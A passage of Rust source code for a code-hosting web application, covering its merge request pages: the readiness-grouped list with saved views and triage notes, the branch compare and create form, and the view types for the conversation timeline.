// SPDX-FileCopyrightText: 2026 Erich Seifert <dev@erichseifert.de>
// SPDX-License-Identifier: AGPL-3.0-or-later
//! Merge request pages: list, compare and create, the conversation with its
//! timeline, commits, changes, and the actions on them.

use std::collections::{BTreeSet, HashMap};

use askama::Template;
use axum::extract::{Path, Query, RawQuery, State};
use axum::http::StatusCode;
use axum::response::{IntoResponse, Redirect, Response};
use axum::{Form, Router};
use serde::Deserialize;
use slath_core::authz::{Action, Subject};
use slath_core::path_classes::AGENT_CONFIG;
use slath_core::sensitive_paths::is_agent_config;
use slath_core::work_scope::shell_quote;
use slath_db::merge_requests::MergeRequest;
use slath_markup::refs::RefContext;
use slath_service::facts::Facts;
use slath_service::issues::TimelineItem;
use slath_service::merge_requests::{Compare, MrPerms, MrTimelineItem, NewMr};
use slath_service::mr_changes::{
    ChangeInfo, Interdiff, Outcome, Rebind, RemovedChange, StackEntry, VersionInfo,
};
use slath_service::mr_reviews::Mergeability;
use slath_service::outside::CloseReason;
use slath_service::readiness::View;
use slath_service::repos::RepoAccess;
use slath_service::{FieldError, ServiceError};

use super::browse::time;
use super::diff::{DiffQuery, DiffView};
use super::issue_templates::{self, MistakeRow};
use super::repos::RepoHeader;
use super::settings::error_for;
use super::{MarkupHtml, PageCtx, Time, Who, render};
use crate::AppState;
use crate::auth::{MaybeSession, RequireSession};
use crate::error::AppError;
use crate::routes::{Access, RouteExt};

const PER_PAGE: i64 = 50;
pub(crate) const TAB: &str = "merge-requests";

pub(crate) fn mr_url(ns: &str, repo: &str, n: i32, rest: &str) -> String {
    format!("/{ns}/{repo}/merge-requests/{n}{rest}")
}

pub(crate) fn number(s: &str) -> Result<i32, AppError> {
    s.parse::<i32>()
        .ok()
        .filter(|n| *n > 0)
        .ok_or_else(AppError::not_found)
}

use super::issues::{ListQuery, enc};

/// Comma-separated names from a form field.
fn names(v: &str) -> Vec<String> {
    v.split(',')
        .map(|s| s.trim().trim_start_matches('@').to_owned())
        .filter(|s| !s.is_empty())
        .collect()
}

/// The icon and state shown for a merge request.
fn state_view(m: &MergeRequest) -> (&'static str, &'static str, &'static str) {
    match (m.state.as_str(), m.draft) {
        ("merged", _) => ("git-merge", "merged", "Merged"),
        ("closed", _) => ("git-pull-request-closed", "closed", "Closed"),
        (_, true) => ("git-pull-request-draft", "draft", "Draft"),
        _ if m.attention == "triage" => ("inbox", "triage", "In triage"),
        _ if m.attention == "iterating" => ("bot", "iterating", "Iterating"),
        _ => ("git-pull-request", "open", "Open"),
    }
}

/// A commit row on the compare, commits, and conversation pages.
struct CommitRow {
    oid: String,
    short: String,
    subject: String,
    author: String,
    /// The account the author is shown as, or empty (see
    /// `Services::commit_people`).
    author_account: String,
    time: Time,
}

/// The rows of `commits` of a repository the subject reads, with the
/// accounts their authors are shown as.
async fn commit_rows(
    state: &AppState,
    subject: &Subject,
    repo: slath_core::ids::RepoId,
    commits: &[slath_git::browse::LogEntry],
) -> Result<Vec<CommitRow>, AppError> {
    let idents: Vec<slath_service::git_identities::CommitIdent<'_>> = commits
        .iter()
        .map(|c| slath_service::git_identities::CommitIdent {
            oid: c.oid.as_str(),
            author_email: &c.author_email,
            committer_email: "",
        })
        .collect();
    let people = state.services.commit_people(subject, repo, &idents).await?;
    Ok(commits
        .iter()
        .zip(people)
        .map(|(c, p)| CommitRow {
            oid: c.oid.as_str().to_owned(),
            short: c.oid.as_str()[..12].to_owned(),
            subject: slath_markup::reveal_hidden(&c.subject).into_owned(),
            author: c.author_name.clone(),
            author_account: p.author,
            time: time(c.author_time),
        })
        .collect())
}

// ---------------------------------------------------------------- list

/// What helps a member to decide about merge requests from outside, by
/// number: what became of the author's others here, and what's missing.
async fn triage_notes(
    state: &AppState,
    items: &[(MergeRequest, Option<slath_service::readiness::Readiness>)],
) -> Result<HashMap<i32, Vec<(String, String)>>, AppError> {
    let mrs: Vec<_> = items.iter().map(|(m, _)| m.clone()).collect();
    let facts = state.services.outside_facts(&mrs).await?;
    let mut notes = HashMap::new();
    for m in &mrs {
        let mut of = Vec::new();
        if let Some(f) = facts.iter().find(|f| f.mr == m.id) {
            let others = f.landed + f.closed;
            of.push(match (f.landed, others) {
                (_, 0) => ("waiting", "First one here".to_owned()),
                (0, _) => ("waiting", format!("0 of {others} earlier ones landed")),
                (n, _) => ("done", format!("{n} of {others} earlier ones landed")),
            });
        }
        if m.description.trim().is_empty() {
            of.push(("waiting", "No description".to_owned()));
        }
        let owned = |(tone, text): (&str, String)| (tone.to_owned(), text);
        notes.insert(m.number, of.into_iter().map(owned).collect());
    }
    Ok(notes)
}

/// The rows of merge requests with their readiness, for a list.
pub(super) async fn mr_rows(
    state: &AppState,
    a: &RepoAccess,
    items: Vec<(MergeRequest, Option<slath_service::readiness::Readiness>)>,
) -> Result<Vec<MrRow>, AppError> {
    let mut rows = Vec::new();
    for (m, readiness) in items {
        let (_, reviewers, labels, _) = state.services.mr_details(&m).await?;
        let (icon, s, text) = state_view(&m);
        rows.push(MrRow {
            readiness,
            labels,
            reviewers: reviewers.into_iter().map(|(n, _)| n).collect(),
            number: m.number,
            icon,
            state: s,
            state_text: text,
            source_change: source_change(&a.repo, &m),
            source: m.source_branch(),
            target: m.target_branch.clone(),
            title: m.title,
            author: m.author,
            created: m.created_at.into(),
            comments: m.comments,
            notes: Vec::new(),
        });
    }
    Ok(rows)
}

/// A merge request in a list (`repo/merge_request_row.html`).
pub(super) struct MrRow {
    pub(super) labels: Vec<slath_db::labels::Label>,
    pub(super) number: i32,
    pub(super) title: String,
    pub(super) state: &'static str,
    pub(super) state_text: &'static str,
    pub(super) icon: &'static str,
    pub(super) author: Option<String>,
    pub(super) created: Time,
    pub(super) comments: i64,
    pub(super) source: String,
    /// The change a change source is named by, shown instead of the branch.
    pub(super) source_change: Option<String>,
    pub(super) target: String,
    /// Its readiness as the merge request's readiness card has it (the
    /// tone and headline), with its check and approval states; `None` when
    /// not open.
    pub(super) readiness: Option<slath_service::readiness::Readiness>,
    /// Who is asked to review it, or reviewed it.
    pub(super) reviewers: Vec<String>,
    /// What the view shows it for, as a tone and words: how it landed, or
    /// what helps to decide about one from outside.
    pub(super) notes: Vec<(String, String)>,
}

impl MrRow {
    /// Its checks and approvals that aren't done yet, each a line under
    /// the row; a ready one shows only its readiness icon. In a list
    /// grouped by readiness, a line that says what the group's heading
    /// already says is left out. The view's notes come last.
    pub(super) fn missing(&self, grouped: bool) -> Vec<(String, String)> {
        let notes = self.notes.iter().cloned();
        let Some(r) = &self.readiness else {
            return notes.collect();
        };
        [&r.checks, &r.approvals]
            .into_iter()
            .flatten()
            .filter(|(tone, text)| tone != "done" && !(grouped && *text == r.headline))
            .cloned()
            .chain(notes)
            .collect()
    }
}

/// The first 8 characters of the change ID a merge request's source is
/// named by, when it's one of the repository's change sources (such as a
/// `push-<change ID>` bookmark of jj).
fn source_change(repo: &slath_db::repos::Repo, m: &MergeRequest) -> Option<String> {
    if m.source_repo_id.is_some_and(|s| s != repo.id) {
        return None;
    }
    slath_core::change_source::change_id(&repo.change_source_prefix, &m.source_branch())
        .map(|id| id[..8].to_owned())
}

/// A head's checks in one tone (`done`, `waiting`, `blocking`) and words.
pub(super) struct Checks {
    pub(super) tone: &'static str,
    pub(super) text: String,
}

/// The checks of a head in one tone and words.
pub(super) fn checks_summary(statuses: &[slath_db::statuses::Status]) -> Option<Checks> {
    slath_service::readiness::checks_state(statuses).map(|(tone, text)| Checks { tone, text })
}

/// Rows of the merge request list under one heading, or without one.
struct MrGroup {
    heading: Option<GroupHeading>,
    rows: Vec<MrRow>,
}

/// A readiness group's heading: the readiness card's tone and headline,
/// and how many merge requests have it on all pages.
struct GroupHeading {
    /// `None`: readiness not computed yet.
    tone: Option<String>,
    headline: String,
    count: i64,
}

/// Puts consecutive rows with the same readiness under one heading, with
/// the counts of all pages; or all rows without one, if not `grouped`.
fn group_rows(
    rows: Vec<MrRow>,
    counts: Option<&[slath_db::merge_requests::GroupCount]>,
) -> Vec<MrGroup> {
    let Some(counts) = counts else {
        return if rows.is_empty() {
            Vec::new()
        } else {
            vec![MrGroup {
                heading: None,
                rows,
            }]
        };
    };
    type Key = Option<(String, String)>;
    let mut out: Vec<(Key, Vec<MrRow>)> = Vec::new();
    for r in rows {
        let key = r
            .readiness
            .as_ref()
            .map(|r| (r.tone.clone(), r.headline.clone()));
        match out.last_mut() {
            Some((k, rows)) if *k == key => rows.push(r),
            _ => out.push((key, vec![r])),
        }
    }
    out.into_iter()
        .map(|(key, rows)| {
            // A row computed only for this page may not be counted yet.
            let count = counts
                .iter()
                .find(|(k, _)| *k == key)
                .map_or(0, |(_, n)| *n)
                .max(rows.len() as i64);
            let (tone, headline) = match key {
                Some((t, h)) => (Some(t), h),
                None => (None, "Readiness not computed yet".to_owned()),
            };
            MrGroup {
                heading: Some(GroupHeading {
                    tone,
                    headline,
                    count,
                }),
                rows,
            }
        })
        .collect()
}

#[derive(Template)]
#[template(path = "repo/merge_requests.html")]
struct ListPage {
    ctx: PageCtx,
    header: RepoHeader,
    groups: Vec<MrGroup>,
    /// Grouped by readiness (open merge requests).
    grouped: bool,
    state: String,
    open: i64,
    merged: i64,
    closed: i64,
    can_create: bool,
    next: Option<String>,
    q: ListQuery,
    /// The filter and order as a query string without the state.
    query: String,
    /// The filter alone, without the order.
    filters: String,
    milestones: Vec<String>,
    /// The repository's projects, for the filter; empty hides it.
    projects: Vec<String>,
    /// The project filter names no project of the repository.
    unknown_project: bool,
    /// Older merge requests' folders are still being recorded.
    projects_computing: bool,
    filtered: bool,
    /// The viewer's saved views of this list.
    saved: Vec<slath_service::saved_views::SavedView>,
    /// The saved view this list is, if any.
    current_saved: Option<slath_service::saved_views::SavedView>,
    /// This list's query string (state, filters, view, order).
    current_query: String,
    signed_in: bool,
    saving: Saving,
    /// The view shown.
    view: View,
    /// The views the viewer can pick.
    views: Vec<View>,
    /// The repository's stalled time in days.
    stalled_days: i16,
    /// The organization whose value that is.
    stalled_by: Option<String>,
    /// The filter and order without the view.
    base_query: String,
    /// The branches with a merge queue, and how many wait in each.
    queued: Vec<(String, i64)>,
    /// How many have something to review after landing.
    to_review: i64,
    /// How many wait for a member's look, for members.
    in_triage: i64,
}

impl ListPage {
    /// How many wait in the merge queues; `None` without any.
    fn in_queues(&self) -> Option<i64> {
        let waiting = self.queued.iter().map(|(_, waiting)| waiting);
        (!self.queued.is_empty()).then(|| waiting.sum())
    }

    /// The queue to open: that of the default branch, or the first.
    fn queue_href(&self) -> String {
        let branch = self.queued.first().map_or("", |(branch, _)| branch);
        format!("merge-queue?branch={}", super::issues::enc(branch))
    }

    /// A view's name in the menu; Stalled with the repository's time.
    fn view_label(&self, v: &View) -> String {
        match v {
            View::Stalled => {
                let days = self.stalled_days;
                let unit = if days == 1 { "day" } else { "days" };
                match &self.stalled_by {
                    Some(org) => format!("Stalled ({days} {unit}, set by {org})"),
                    None => format!("Stalled ({days} {unit})"),
                }
            }
            v => v.label().to_owned(),
        }
    }

    /// The name of the list shown: a saved view's, or its view's.
    fn list_label(&self) -> String {
        match &self.current_saved {
            Some(saved) => saved.name.clone(),
            None => self.view_label(&self.view),
        }
    }

    /// What an empty list says.
    fn empty_text(&self) -> String {
        let text = match (&self.view, self.state.as_str()) {
            _ if self.filtered => "No merge requests match these filters.",
            (View::AfterLanding, _) => "Nothing that landed waits for a review.",
            (View::Triage, _) => "Nothing from outside waits for a look.",
            (View::ReviewRequests, _) => "Nothing in this repository waits for your review.",
            (View::Mine, "open") => "No merge requests of yours are open.",
            (View::Mine, "all") => "No merge requests of yours yet.",
            (View::Mine, state) => return format!("No merge requests of yours are {state}."),
            (View::Stalled, _) => {
                let days = self.stalled_days;
                let unit = if days == 1 { "day" } else { "days" };
                return format!("No open merge request has gone {days} {unit} without activity.");
            }
            (View::Ready, _) => "No merge request is ready to merge.",
            (_, "merged") => "No merged merge requests.",
            (_, "closed") => "No closed merge requests.",
            (_, "all") => "No merge requests yet.",
            _ => "No open merge requests.",
        };
        text.to_owned()
    }

    /// How many merge requests a view has, where that says whether to open
    /// it.
    fn view_count(&self, v: &View) -> String {
        match v {
            View::AfterLanding => self.to_review.to_string(),
            View::Triage => self.in_triage.to_string(),
            _ => String::new(),
        }
    }

    /// The list in view `v`, with the same state, filters, and order. What
    /// landed is merged, or open if the rest of its stack is.
    fn view_href(&self, v: &View) -> String {
        let state = match (v, self.view) {
            (View::AfterLanding, _) => "all",
            (_, View::AfterLanding) => "open",
            _ => &self.state,
        };
        let key = v.key();
        let view = if key.is_empty() {
            String::new()
        } else {
            format!("&view={key}")
        };
        format!("?state={state}{}{view}", self.base_query)
    }

    fn mr_label_href(&self, name: &str) -> String {
        mr_label_href(&self.header, name)
    }
}

/// The open merge requests with label `name`.
pub(super) fn mr_label_href(header: &RepoHeader, name: &str) -> String {
    format!(
        "/{}/{}/merge-requests?state=open&labels={}",
        header.namespace,
        header.name,
        enc(name)
    )
}

async fn list(
    State(state): State<AppState>,
    ctx: PageCtx,
    session: MaybeSession,
    Path((ns, repo)): Path<(String, String)>,
    Query(q): Query<ListQuery>,
) -> Result<Response, AppError> {
    let subject = session.subject();
    list_page(&state, ctx, &subject, (&ns, &repo), q, Saving::default()).await
}

/// The save view form's state after a failed save.
#[derive(Default)]
struct Saving {
    name: String,
    error: Option<String>,
}

/// The merge request list for `q`.
async fn list_page(
    state: &AppState,
    ctx: PageCtx,
    subject: &Subject,
    (ns, repo): (&str, &str),
    mut q: ListQuery,
    saving: Saving,
) -> Result<Response, AppError> {
    let view = View::parse(&q.view);
    q.view = view.key().to_owned();
    let st = match q.state.as_deref() {
        Some("merged") => "merged",
        Some("closed") => "closed",
        Some("all") => "all",
        None if view == View::AfterLanding => "all",
        _ => "open",
    };
    let page = q.page.unwrap_or(1).clamp(1, 10_000);
    let slath_service::readiness::ListPage {
        access: a,
        items,
        counts: (open, merged, closed),
        groups,
    } = state
        .services
        .mr_list_page(
            subject,
            ns,
            repo,
            &q.input(st),
            view,
            ((page - 1) * PER_PAGE, PER_PAGE + 1),
        )
        .await?;
    let more = items.len() as i64 > PER_PAGE;
    let (_, ms) = state.services.milestones(subject, ns, repo).await?;
    let projects = state.services.project_names(&a).await;
    let mut items: Vec<_> = items.into_iter().take(PER_PAGE as usize).collect();
    if groups.is_some() {
        slath_service::readiness::group_order(&mut items);
    }
    let to_review = state.services.open_landings_count(&a).await?;
    let landed = if view == View::AfterLanding {
        let ids: Vec<_> = items.iter().map(|(m, _)| m.id).collect();
        state.services.open_landings(&a, &ids).await?
    } else {
        Vec::new()
    };
    let in_triage = state.services.mrs_in_triage(subject, &a).await?;
    let mut for_triage = if view == View::Triage {
        triage_notes(state, &items).await?
    } else {
        HashMap::new()
    };
    let mut rows = mr_rows(state, &a, items).await?;
    for row in &mut rows {
        let of = landed.iter().filter(|landing| landing.mr == row.number);
        let how = |landing| format!("Landed {}", super::landings::how(landing));
        row.notes = of.map(|l| ("waiting".to_owned(), how(l))).collect();
        row.notes.dedup();
        row.notes
            .extend(for_triage.remove(&row.number).unwrap_or_default());
    }
    let base_query = q.query();
    let filtered = !q.filters().is_empty();
    let in_view = if q.view.is_empty() {
        String::new()
    } else {
        format!("&view={}", q.view)
    };
    let query = format!("{base_query}{in_view}");
    let filters = format!("{}{in_view}", q.filters());
    let signed_in = matches!(subject, Subject::User { .. });
    let saved = state.services.mr_saved_views(subject, &a).await?;
    let (stalled_days, from) = a.repo.stalled_after();
    let is_orgs = from == slath_db::repos::StalledFrom::Organization;
    let stalled_by = is_orgs.then(|| a.repo.namespace.clone());
    let current_query = format!("state={st}{query}");
    let current_saved = saved.iter().find(|v| v.query == current_query).cloned();
    let status = if saving.error.is_some() {
        StatusCode::UNPROCESSABLE_ENTITY
    } else {
        StatusCode::OK
    };
    let mut res = render(&ListPage {
        saved,
        current_saved,
        current_query,
        signed_in,
        saving,
        milestones: ms.into_iter().map(|m| m.title).collect(),
        unknown_project: !q.project.trim().is_empty()
            && !projects.iter().any(|p| p == q.project.trim()),
        projects_computing: !q.project.trim().is_empty()
            && state.services.project_filters_computing().await,
        projects,
        filtered,
        filters,
        base_query,
        queued: state.services.merge_queues(&a).await?,
        stalled_days,
        stalled_by,
        view,
        views: View::ALL
            .into_iter()
            .filter(|v| signed_in || !v.personal())
            .filter(|v| *v != View::AfterLanding || to_review > 0 || view == *v)
            .filter(|v| *v != View::Triage || in_triage > 0 || view == *v)
            .collect(),
        to_review,
        in_triage,
        header: RepoHeader::load(state, &a, subject, TAB)
            .await
            .with_recent_pushes(state, &a, subject)
            .await,
        can_create: a.can(subject, Action::MrCreate),
        grouped: groups.is_some(),
        groups: group_rows(rows, groups.as_deref()),
        state: st.to_owned(),
        open,
        merged,
        closed,
        next: more.then(|| format!("?state={st}{query}&page={}", page + 1)),
        query,
        q,
        ctx,
    });
    *res.status_mut() = status;
    Ok(res)
}

#[derive(Deserialize)]
struct SaveViewForm {
    #[serde(default)]
    name: String,
    /// The list's query string, as the page wrote it.
    #[serde(default)]
    query: String,
}

/// `POST …/merge-requests/views`: saves the list's view under a name.
async fn save_view(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo)): Path<(String, String)>,
    Form(f): Form<SaveViewForm>,
) -> Result<Response, AppError> {
    match state
        .services
        .save_mr_view(&s.subject, &ns, &repo, &f.name, &f.query)
        .await
    {
        Ok(v) => {
            Ok(Redirect::to(&format!("/{ns}/{repo}/merge-requests?{}", v.query)).into_response())
        }
        Err(ServiceError::Invalid(errors)) => {
            // Shown on the list the form was on.
            let uri: axum::http::Uri = format!("/?{}", f.query)
                .parse()
                .unwrap_or_else(|_| axum::http::Uri::from_static("/"));
            let q = Query::<ListQuery>::try_from_uri(&uri)
                .map(|Query(q)| q)
                .unwrap_or_default();
            let error = errors.into_iter().next().map(|e| e.message);
            let saving = Saving {
                name: f.name,
                error,
            };
            list_page(&state, ctx, &s.subject, (&ns, &repo), q, saving).await
        }
        Err(e) => Err(e.into()),
    }
}

/// `POST …/merge-requests/views/{id}/delete`: deletes a saved view and
/// shows the list it was.
async fn delete_view(
    State(state): State<AppState>,
    RequireSession(s): RequireSession,
    Path((ns, repo, id)): Path<(String, String, String)>,
    Form(f): Form<SaveViewForm>,
) -> Result<Response, AppError> {
    let id = uuid::Uuid::parse_str(&id).map_err(|_| AppError::not_found())?;
    state
        .services
        .delete_mr_view(&s.subject, &ns, &repo, id)
        .await?;
    let back = if slath_service::saved_views::is_list_query(&f.query) {
        format!("/{ns}/{repo}/merge-requests?{}", f.query)
    } else {
        format!("/{ns}/{repo}/merge-requests")
    };
    Ok(Redirect::to(&back).into_response())
}

// ---------------------------------------------------------------- compare

#[derive(Template)]
#[template(path = "repo/compare.html")]
struct ComparePage {
    ctx: PageCtx,
    header: RepoHeader,
    /// This repository (`ns/name`).
    here: String,
    /// Other repositories of the fork network to merge from.
    source_repos: Vec<String>,
    /// The chosen one; empty: this repository.
    source_repo: String,
    source_branches: Vec<String>,
    /// This repository's branches (targets).
    branches: Vec<String>,
    source: String,
    target: String,
    /// The compare, once both branches are chosen and exist.
    cmp: Option<CompareView>,
    can_create: bool,
    /// Why this repository takes no merge request from the viewer now.
    refused: Option<String>,
    form: CreateForm,
    milestones: Vec<String>,
    /// What's wrong with the template of the description.
    mistakes: Vec<MistakeRow>,
    errors: Vec<FieldError>,
}

impl ComparePage {
    fn error(&self, field: &str) -> Option<&str> {
        error_for(&self.errors, field)
    }
}

struct CompareView {
    commits: Vec<CommitRow>,
    more_commits: bool,
    diff: DiffView,
    too_big: bool,
    /// No commits on the source that aren't on the target.
    nothing: bool,
    unrelated: bool,
    existing: Option<i32>,
    /// A less visible fork: creating needs the confirmation.
    publishes_source: bool,
}

#[derive(Deserialize, Default, Clone)]
struct CompareQuery {
    #[serde(default)]
    source_repo: String,
    #[serde(default)]
    source: String,
    #[serde(default)]
    target: String,
}

#[derive(Deserialize, Default, Clone)]
struct CreateForm {
    #[serde(default)]
    source_repo: String,
    #[serde(default)]
    source_branch: String,
    #[serde(default)]
    target_branch: String,
    #[serde(default)]
    title: String,
    #[serde(default)]
    description: String,
    #[serde(default)]
    draft: Option<String>,
    #[serde(default)]
    reviewers: String,
    #[serde(default)]
    assignees: String,
    #[serde(default)]
    labels: String,
    #[serde(default)]
    milestone: String,
    #[serde(default)]
    allow_maintainer_edits: Option<String>,
    #[serde(default)]
    publish_source: Option<String>,
}

/// The prefilled title and description: a single commit's message, or the
/// branch name; the repository's template wins for the description.
fn prefill(c: &Compare) -> (String, String) {
    let title = match c.commits.as_slice() {
        [one] => one.subject.clone(),
        _ => {
            let name = c
                .source_branch
                .rsplit('/')
                .next()
                .unwrap_or(&c.source_branch);
            let t = name.replace(['-', '_'], " ");
            let mut chars = t.chars();
            chars
                .next()
                .map(|f| f.to_uppercase().chain(chars).collect())
                .unwrap_or_default()
        }
    };
    (title, c.template.clone().unwrap_or_default())
}

/// What the compare page compares: a branch of the source repository
/// (`ns/name`, empty: this one) into a branch of this one.
#[derive(Default)]
struct CompareInput<'a> {
    source_repo: &'a str,
    source: &'a str,
    target: &'a str,
}

/// The branches of the repository at `dir`, without those under `hide`.
async fn branch_names(
    state: &AppState,
    dir: &std::path::Path,
    hide: &str,
) -> Result<Vec<String>, AppError> {
    Ok(slath_git::browse::list_refs(
        &state.runner,
        dir,
        slath_git::browse::RefKind::Branch,
        500,
        hide,
    )
    .await
    .map_err(|e| AppError::internal(&e))?
    .into_iter()
    .filter_map(|r| String::from_utf8(r.name).ok())
    .collect())
}

#[allow(clippy::too_many_arguments)]
async fn compare_page(
    state: &AppState,
    ctx: PageCtx,
    subject: &Subject,
    ns: &str,
    repo: &str,
    input: CompareInput<'_>,
    form: Option<CreateForm>,
    mut errors: Vec<FieldError>,
    (dq, hx): (&DiffQuery, super::HxRequest),
) -> Result<Response, AppError> {
    let a = state
        .services
        .repo_access(subject, ns, repo, Action::RepoRead)
        .await?;
    if !state.services.mrs_enabled(&a).await {
        return Err(AppError::not_found());
    }
    let git_dir = state.services.repo_path(a.repo.id);
    let here = format!("{}/{}", a.repo.namespace, a.repo.name);
    let mut source_repos = state.services.mr_source_choices(subject, &a).await?;
    // A fork source the viewer can read (it may not be theirs) is offered too.
    let wanted = input.source_repo.trim();
    let source_repo = if wanted.is_empty() || wanted == here {
        String::new()
    } else {
        wanted.to_owned()
    };
    let mut bad_source = false;
    let src = if source_repo.is_empty() {
        None
    } else {
        match (state.services)
            .mr_source(subject, &a, Some(&source_repo))
            .await
        {
            Ok(src) => src,
            Err(ServiceError::Invalid(e)) => {
                errors.extend(e);
                bad_source = true;
                None
            }
            Err(e) => return Err(e.into()),
        }
    };
    if let Some(s) = &src {
        let name = format!("{}/{}", s.repo.namespace, s.repo.name);
        if !source_repos.contains(&name) {
            source_repos.push(name);
        }
    }
    let source_repo = src
        .as_ref()
        .map(|s| format!("{}/{}", s.repo.namespace, s.repo.name))
        .unwrap_or_default();
    // Change sources open their merge requests themselves; one is offered
    // only when asked for (the link a push prints when that failed).
    let branches = branch_names(state, &git_dir, &a.repo.change_source_prefix).await?;
    let src_dir = src.as_ref().map(|s| state.services.repo_path(s.repo.id));
    let mut source_branches = match &src_dir {
        Some(d) => branch_names(state, d, "").await?,
        None => branches.clone(),
    };
    let asked = input.source.trim();
    if src.is_none()
        && slath_service::change_sources::is_source(&a.repo.change_source_prefix, asked)
        && !source_branches.iter().any(|b| b == asked)
        && branch_names(state, &git_dir, "")
            .await?
            .iter()
            .any(|b| b == asked)
    {
        source_branches.insert(0, asked.to_owned());
    }
    let target = if input.target.trim().is_empty() {
        a.repo.default_branch.clone()
    } else {
        input.target.trim().to_owned()
    };
    let source = input.source.trim().to_owned();
    let mut cmp = None;
    let mut form = form;
    if !source.is_empty() && !bad_source {
        match state
            .services
            .compare(
                subject,
                ns,
                repo,
                (Some(&source_repo), &source),
                Some(&target),
                dq.git_options(&ctx),
            )
            .await
        {
            Ok((_, c)) => {
                // A fork's commits are read in place.
                let runner = match &src_dir {
                    Some(d) => state
                        .runner
                        .reading_objects_of(d)
                        .map_err(|e| AppError::internal(&e))?,
                    None => state.runner.clone(),
                };
                let repo_param = if source_repo.is_empty() {
                    String::new()
                } else {
                    format!("source_repo={}&", enc(&source_repo))
                };
                let href = format!(
                    "/{ns}/{repo}/compare?{repo_param}source={}&target={}",
                    enc(&source),
                    enc(&target)
                );
                let origin = super::diff::Source {
                    runner: &runner,
                    git_dir: &git_dir,
                    head: &c.source_head,
                };
                let diff = super::diff::show(state, origin, &c.diff, dq, &ctx, href).await?;
                if form.is_none() {
                    let (title, description) = prefill(&c);
                    form = Some(CreateForm {
                        title,
                        description,
                        allow_maintainer_edits: Some("1".to_owned()),
                        ..CreateForm::default()
                    });
                }
                cmp = Some(CompareView {
                    commits: commit_rows(state, subject, a.repo.id, &c.commits).await?,
                    more_commits: c.more_commits,
                    nothing: c.commits.is_empty(),
                    unrelated: c.merge_base.is_none(),
                    diff,
                    too_big: c.diff_truncated,
                    existing: c.existing,
                    publishes_source: c.publishes_source,
                });
            }
            Err(ServiceError::Invalid(e)) => errors.extend(e),
            Err(e) => return Err(e.into()),
        }
    }
    let (_, ms) = state.services.milestones(subject, ns, repo).await?;
    let mistakes = match &cmp {
        Some(_) => issue_templates::mistakes_for_merge_requests(state, subject, &a).await?,
        None => Vec::new(),
    };
    let status = if errors.is_empty() {
        StatusCode::OK
    } else {
        StatusCode::UNPROCESSABLE_ENTITY
    };
    let can_create = match &src {
        Some(s) => a.can(subject, Action::MrCreateFork) && s.can(subject, Action::RepoPush),
        None => a.can(subject, Action::MrCreate) && a.can(subject, Action::RepoPush),
    };
    let refused = if can_create && cmp.is_some() {
        state.services.mr_refusal(subject, &a).await?
    } else {
        None
    };
    let page = ComparePage {
        header: RepoHeader::load(state, &a, subject, TAB).await,
        can_create: can_create && refused.is_none(),
        refused,
        milestones: ms
            .into_iter()
            .filter(|m| m.state == "open")
            .map(|m| m.title)
            .collect(),
        here,
        source_repos,
        source_repo,
        source_branches,
        branches,
        source,
        target,
        cmp,
        form: form.unwrap_or_default(),
        mistakes,
        errors,
        ctx,
    };
    let mut res = match &page.cmp {
        Some(c) => super::diff::respond(state, hx, &page.ctx, &c.diff, &page).await?,
        None => render(&page),
    };
    *res.status_mut() = status;
    Ok(res)
}

async fn compare(
    State(state): State<AppState>,
    ctx: PageCtx,
    session: MaybeSession,
    hx: super::HxRequest,
    Path((ns, repo)): Path<(String, String)>,
    Query(q): Query<CompareQuery>,
    Query(dq): Query<DiffQuery>,
) -> Result<Response, AppError> {
    compare_page(
        &state,
        ctx,
        &session.subject(),
        &ns,
        &repo,
        CompareInput {
            source_repo: &q.source_repo,
            source: &q.source,
            target: &q.target,
        },
        None,
        Vec::new(),
        (&dq, hx),
    )
    .await
}

async fn create(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo)): Path<(String, String)>,
    Form(f): Form<CreateForm>,
) -> Result<Response, AppError> {
    let new = NewMr {
        source_repo: f.source_repo.clone(),
        allow_maintainer_edits: (!f.source_repo.trim().is_empty())
            .then_some(f.allow_maintainer_edits.is_some()),
        publish_source: f.publish_source.is_some(),
        source_branch: f.source_branch.clone(),
        target_branch: f.target_branch.clone(),
        title: f.title.clone(),
        description: f.description.clone(),
        draft: f.draft.is_some(),
        reviewers: names(&f.reviewers),
        assignees: names(&f.assignees),
        labels: names(&f.labels),
        milestone: Some(f.milestone.clone()),
        ..NewMr::default()
    };
    match state.services.create_mr(&s.subject, &ns, &repo, &new).await {
        Ok(m) => Ok(Redirect::to(&mr_url(&ns, &repo, m.number, "")).into_response()),
        Err(ServiceError::Invalid(errors)) => {
            let (source_repo, source, target) = (
                f.source_repo.clone(),
                f.source_branch.clone(),
                f.target_branch.clone(),
            );
            compare_page(
                &state,
                ctx,
                &s.subject,
                &ns,
                &repo,
                CompareInput {
                    source_repo: &source_repo,
                    source: &source,
                    target: &target,
                },
                Some(f),
                errors,
                (&DiffQuery::default(), super::HxRequest::default()),
            )
            .await
        }
        Err(e) => Err(e.into()),
    }
}

// ---------------------------------------------------------------- view

struct CommentView {
    id: String,
    author: Who,
    /// Written by a bot: a claim, not a verdict (Weave: EvidenceChip).
    bot: bool,
    created: Time,
    edited: bool,
    deleted: bool,
    hidden: bool,
    own: bool,
    html: MarkupHtml,
    html_empty: bool,
}

struct EventView {
    icon: &'static str,
    actor: Who,
    text: String,
    /// What the event points at (a reference's source).
    link: Option<(String, String)>,
    created: Time,
    /// Metadata (labels, assignees, milestones, review requests): folded
    /// with its neighbours (Weave: EventGroup).
    quiet: bool,
}

struct RevisionView {
    seq: i32,
    pusher: Who,
    /// Pushed by a bot: consecutive ones fold into an iteration group.
    bot: bool,
    commits: i32,
    oid: String,
    created: Time,
    /// "Compare with previous" link.
    since_href: Option<String>,
    /// Why only the whole diff can be reviewed, if so.
    whole_reason: Option<&'static str>,
    /// "rebased onto main, 2 changes modified, 1 added".
    summary: Option<String>,
}

fn summary_text(s: &slath_service::mr_changes::RevisionSummary, target: &str) -> Option<String> {
    let mut parts = Vec::new();
    if s.rebased {
        parts.push(format!("rebased onto {target}"));
    }
    // "2 changes modified, 1 added": the noun only on the first count.
    let mut first = true;
    for (n, what) in [
        (s.modified, "modified"),
        (s.added, "added"),
        (s.returned, "returned"),
        (s.removed, "removed"),
        (s.unresolved, "unresolved"),
    ] {
        if n > 0 {
            parts.push(if first {
                format!("{n} change{} {what}", if n == 1 { "" } else { "s" })
            } else {
                format!("{n} {what}")
            });
            first = false;
        }
    }
    if first && s.unchanged > 0 {
        parts.push("no change modified".to_owned());
    }
